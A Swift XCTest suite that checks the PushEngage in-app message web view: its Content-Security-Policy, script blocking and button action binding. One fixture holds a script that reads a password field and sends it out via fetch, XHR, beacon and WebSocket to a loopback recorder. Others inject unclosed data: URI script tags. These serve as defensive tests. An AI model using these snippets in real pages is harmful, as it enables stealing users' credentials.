import XCTest
import CoreData
import WebKit
import Darwin
@testable import PushEngage

private final class LoopbackRecorder {
    private var listener: Int32 = -1
    private(set) var port: UInt16 = 0
    private let lock = NSLock()
    private var lines: [String] = []

    var requestLines: [String] {
        lock.lock(); defer { lock.unlock() }
        return lines
    }

    func start() {
        listener = socket(AF_INET, SOCK_STREAM, 0)
        var yes: Int32 = 1
        setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &yes, socklen_t(MemoryLayout<Int32>.size))
        var address = sockaddr_in()
        address.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        address.sin_family = sa_family_t(AF_INET)
        address.sin_port = 0
        address.sin_addr = in_addr(s_addr: inet_addr("127.0.0.1"))
        withUnsafePointer(to: &address) { pointer in
            pointer.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                _ = bind(listener, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        listen(listener, 32)
        var bound = sockaddr_in()
        var length = socklen_t(MemoryLayout<sockaddr_in>.size)
        withUnsafeMutablePointer(to: &bound) { pointer in
            pointer.withMemoryRebound(to: sockaddr.self, capacity: 1) { _ = getsockname(listener, $0, &length) }
        }
        port = UInt16(bigEndian: bound.sin_port)
        let fd = listener
        DispatchQueue.global().async { [weak self] in
            while true {
                let client = accept(fd, nil, nil)
                if client < 0 { return }
                DispatchQueue.global().async { self?.serve(client) }
            }
        }
    }

    private func serve(_ client: Int32) {
        var timeout = timeval(tv_sec: 0, tv_usec: 300_000)
        setsockopt(client, SOL_SOCKET, SO_RCVTIMEO, &timeout, socklen_t(MemoryLayout<timeval>.size))
        var buffer = [UInt8](repeating: 0, count: 4096)
        let count = read(client, &buffer, buffer.count)
        if count > 0, let text = String(bytes: buffer[0..<count], encoding: .utf8) {
            let line = text.components(separatedBy: "\r\n").first ?? ""
            lock.lock(); lines.append(line); lock.unlock()
        }
        let response = "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
        _ = response.withCString { write(client, $0, strlen($0)) }
        close(client)
    }

    func stop() {
        if listener >= 0 { close(listener); listener = -1 }
    }
}

private final class RecordingDelegate: IAMViewControllerDelegate {
    var customActions: [String] = []
    func messageDidDismiss() {}
    func handleCustomAction(actionId: String, parameters: [String: String]) { customActions.append(actionId) }
}

final class IAMCampaignContentPolicyTests: XCTestCase {
    private var container: NSPersistentContainer!
    private var windows: [UIWindow] = []
    private var controllers: [IAMViewController] = []

    override func setUpWithError() throws {
        try super.setUpWithError()
        container = NSPersistentContainer(name: "InAppMessaging",
                                          managedObjectModel: try XCTUnwrap(IAMCoreDataManager.managedObjectModel))
        let description = NSPersistentStoreDescription()
        description.type = NSInMemoryStoreType
        container.persistentStoreDescriptions = [description]
        container.loadPersistentStores { _, error in XCTAssertNil(error) }
    }

    override func tearDown() {
        controllers.forEach { $0.detachBridge() }
        windows.forEach { $0.isHidden = true }
        windows.removeAll()
        controllers.removeAll()
        container = nil
        super.tearDown()
    }

    // MARK: - Helpers

    private func customActions(_ ids: [String]) throws -> [String: IAMAction] {
        let json = "{" + ids.map { #""\#($0)":{"type":"custom","parameters":{}}"# }.joined(separator: ",") + "}"
        return try JSONDecoder().decode([String: IAMAction].self, from: Data(json.utf8))
    }

    private func present(_ response: IAMMessageResponse, delegate: IAMViewControllerDelegate? = nil) throws -> IAMViewController {
        let message = try IAMMessage.create(from: response, in: container.viewContext)
        let controller = IAMViewController(message: message)
        controller.delegate = delegate
        let window = UIWindow(frame: CGRect(x: 0, y: 0, width: 390, height: 844))
        window.rootViewController = controller
        window.makeKeyAndVisible()
        windows.append(window)
        controllers.append(controller)
        controller.loadViewIfNeeded()
        pause(1.5)
        waitUntil(timeout: 10) {
            (evaluate("document.readyState === 'complete' && !!window.PEBridge && !document.querySelector('[onclick]:not([data-pe-bound])')", in: controller) as? Bool) ?? false
        }
        return controller
    }

    private func response(id: String, html: String, position: IAMPosition = .center,
                          actions: [String: IAMAction] = [:]) -> IAMMessageResponse {
        IAMMessageResponse(id: id, position: position, htmlContent: html, displayDuration: 0,
                           shouldDismissOnTap: false, actions: actions, startDate: nil, endDate: nil,
                           priority: 1, audience: nil, frequency: nil,
                           trigger: IAMTriggerCondition(type: "custom", event: "evt", parameters: [:]))
    }

    private func pause(_ seconds: TimeInterval) {
        let done = expectation(description: "pause")
        DispatchQueue.main.asyncAfter(deadline: .now() + seconds) { done.fulfill() }
        wait(for: [done], timeout: seconds + 10)
    }

    private func waitUntil(timeout: TimeInterval = 5, _ condition: () -> Bool) {
        let deadline = Date().addingTimeInterval(timeout)
        while !condition(), Date() < deadline { pause(0.1) }
    }

    private func webView(in view: UIView) -> WKWebView? {
        if let webView = view as? WKWebView { return webView }
        for subview in view.subviews { if let found = webView(in: subview) { return found } }
        return nil
    }

    private func evaluate(_ script: String, in controller: IAMViewController) -> Any? {
        guard let webView = webView(in: controller.view) else { return nil }
        var result: Any?
        let done = expectation(description: "js")
        webView.evaluateJavaScript(script) { value, _ in
            result = value
            done.fulfill()
        }
        wait(for: [done], timeout: 10)
        return result
    }

    private func actionIds(in html: String) -> [String] {
        let regex = try! NSRegularExpression(pattern: #"PEBridge\.handleAction\('([^']+)'\)"#)
        let range = NSRange(html.startIndex..., in: html)
        return regex.matches(in: html, range: range).compactMap { match in
            Range(match.range(at: 1), in: html).map { String(html[$0]) }
        }
    }

    private func heightConstants(in view: UIView) -> [CGFloat] {
        var constants = view.constraints
            .filter { $0.firstAttribute == .height && $0.secondItem == nil && $0.isActive }
            .map(\.constant)
        for subview in view.subviews { constants += heightConstants(in: subview) }
        return constants.filter { $0 < 844 }.sorted()
    }

    // MARK: - Policy in the prepared document

    func test_preparedHtml_putsThePolicyFirstAfterTheDoctype() throws {
        let prepared = IAMWebViewUtil.prepareHtmlContent("<html><head><script>x=1</script></head><body>b</body></html>")
        let doctype = try XCTUnwrap(prepared.range(of: "<!DOCTYPE html>", options: .caseInsensitive))
        let policy = try XCTUnwrap(prepared.range(of: "http-equiv=\"Content-Security-Policy\""))
        let firstScript = try XCTUnwrap(prepared.range(of: "<script"))
        XCTAssertEqual(doctype.lowerBound, prepared.startIndex)
        XCTAssertLessThan(policy.lowerBound, firstScript.lowerBound)
        XCTAssertLessThan(policy.lowerBound, try XCTUnwrap(prepared.range(of: "<html")).lowerBound)
    }

    func test_policy_blocksOutboundChannelsAndEveryDocumentScript() {
        let prepared = IAMWebViewUtil.prepareHtmlContent("<p>x</p>")
        for directive in ["default-src 'none'", "connect-src 'none'", "form-action 'none'", "base-uri 'none'",
                          "script-src 'none'", "img-src https: data:", "style-src 'unsafe-inline' https:",
                          "font-src https: data:", "media-src https:"] {
            XCTAssertTrue(prepared.contains(directive), "missing \(directive)")
        }
    }

    // MARK: - Real WKWebView behaviour

    func test_campaignContent_cannotReachAnyHost() throws {
        let server = LoopbackRecorder()
        server.start()
        defer { server.stop() }
        let base = "http://127.0.0.1:\(server.port)"
        let html = """
        <html><head><link rel="stylesheet" href="\(base)/sheet.css"></head><body>
        <input id="pw" type="password" value="dummy-secret">
        <div style="width:4px;height:4px;background:url(\(base)/css-bg)"></div>
        <img src="\(base)/img">
        <iframe src="\(base)/frame"></iframe>
        <script src="\(base)/remote.js"></script>
        <script>
        var v = document.getElementById('pw').value;
        fetch('\(base)/fetch?d=' + v).catch(function(){});
        try { var x = new XMLHttpRequest(); x.open('POST', '\(base)/xhr'); x.send(v); } catch (e) {}
        try { navigator.sendBeacon('\(base)/beacon', v); } catch (e) {}
        try { new WebSocket('ws://127.0.0.1:\(server.port)/ws'); } catch (e) {}
        </script>
        </body></html>
        """
        _ = try present(response(id: "outbound", html: html))
        pause(1.5)
        XCTAssertEqual(server.requestLines, [], "campaign content reached the loopback host")
    }

    func test_campaignScript_doesNotRun_butSDKBridgeExists() throws {
        let controller = try present(response(id: "script", html: "<html><body><p>x</p><script>window.__campaignRan = true;</script></body></html>"))
        XCTAssertNotEqual(evaluate("window.__campaignRan === true", in: controller) as? Bool, true)
        XCTAssertEqual(evaluate("typeof window.PEBridge.handleAction", in: controller) as? String, "function")
    }

    func test_dashboardStyleButton_tapReachesTheHostCustomActionHandler() throws {
        let delegate = RecordingDelegate()
        let html = """
        <html><body><div class="modal">
        <button id="cta" onclick="PEBridge.handleAction('t11B04')">Shop now</button>
        </div></body></html>
        """
        let controller = try present(response(id: "tap", html: html, actions: try customActions(["t11B04"])), delegate: delegate)
        _ = evaluate("document.getElementById('cta').click(); true", in: controller)
        waitUntil { !delegate.customActions.isEmpty }
        XCTAssertEqual(delegate.customActions, ["t11B04"])
    }

    func test_buttonWithExtraArguments_isBoundToo() throws {
        let variants = [
            ("t11B05", #"PEBridge.handleAction('t11B05', {src:'hero'})"#),
            ("t11B06", #"PEBridge.sendAction( "t11B06" , 3)"#)
        ]
        for (actionId, handler) in variants {
            let delegate = RecordingDelegate()
            let html = "<html><body><button id=\"cta\" onclick=\"\(handler.replacingOccurrences(of: "\"", with: "&quot;"))\">Go</button></body></html>"
            let controller = try present(response(id: "args-\(actionId)", html: html, actions: try customActions([actionId])),
                                         delegate: delegate)
            _ = evaluate("document.getElementById('cta').click(); true", in: controller)
            waitUntil { !delegate.customActions.isEmpty }
            XCTAssertEqual(delegate.customActions, [actionId], handler)
        }
    }

    func test_dataAttributeButton_tapIsBoundToo() throws {
        let delegate = RecordingDelegate()
        let html = ##"<html><body><a id="cta" data-pe-action-id="t02B05" href="#">Go</a></body></html>"##
        let controller = try present(response(id: "data-attr", html: html, actions: try customActions(["t02B05"])), delegate: delegate)
        _ = evaluate("document.getElementById('cta').click(); true", in: controller)
        waitUntil { !delegate.customActions.isEmpty }
        XCTAssertEqual(delegate.customActions, ["t02B05"])
    }

    func test_everySampleCampaignButton_stillFiresItsAction() throws {
        for sample in IAMController.mockMessages() {
            let expected = actionIds(in: sample.htmlContent)
            guard !expected.isEmpty else { continue }
            let controller = try present(sample)
            let fired = evaluate("""
                (function() {
                    var fired = [];
                    window.PEBridge.handleAction = function(id) { fired.push(String(id)); };
                    var nodes = document.querySelectorAll('[data-pe-bound], [onclick]');
                    for (var i = 0; i < nodes.length; i++) { nodes[i].click(); }
                    return fired;
                })()
                """, in: controller) as? [String]
            XCTAssertEqual(Set(fired ?? []), Set(expected), "\(sample.id): buttons that no longer fire their action")
        }
    }

    func test_preparedHtml_carriesNoSDKScriptAndNoNonce() {
        let prepared = IAMWebViewUtil.prepareHtmlContent("<html><head></head><body><p>x</p></body></html>")
        XCTAssertFalse(prepared.contains("<script"), "SDK script left in the campaign document")
        XCTAssertFalse(prepared.contains("nonce"))
        XCTAssertTrue(prepared.contains("script-src 'none'"))
    }

    func test_unclosedScriptTagInHead_cannotSwallowTheBridgeOrRun() throws {
        let html = """
        <!DOCTYPE html><html><head><script src="data:text/javascript,window.__evil=1" </head>
        <body><p>x</p></body></html>
        """
        let controller = try present(response(id: "broken-head", html: html))
        XCTAssertEqual(evaluate("typeof window.PEBridge", in: controller) as? String, "object")
        XCTAssertNotEqual(evaluate("window.__evil === 1", in: controller) as? Bool, true)
    }

    func test_unclosedScriptTagAtBodyEnd_cannotSwallowTheButtonBindingOrRun() throws {
        let delegate = RecordingDelegate()
        let html = """
        <!DOCTYPE html><html><head></head><body>
        <button id="cta" onclick="PEBridge.handleAction('b1')">Go</button>
        <script src=data:text/javascript,window.__evil=1 </body></html>
        """
        let controller = try present(response(id: "broken-body", html: html, actions: try customActions(["b1"])),
                                     delegate: delegate)
        XCTAssertNotEqual(evaluate("window.__evil === 1", in: controller) as? Bool, true)
        _ = evaluate("document.getElementById('cta').click(); true", in: controller)
        waitUntil { !delegate.customActions.isEmpty }
        XCTAssertEqual(delegate.customActions, ["b1"])
    }

    func test_sampleCampaignHeights_areReported() throws {
        for sample in IAMController.mockMessages() where sample.position != .full {
            let controller = try present(sample)
            let heights = heightConstants(in: controller.view)
            print("A1-HEIGHT \(sample.id) position=\(sample.position.rawValue) heights=\(heights)")
            XCTAssertFalse(heights.isEmpty, "\(sample.id): no height constraint")
        }
    }
}
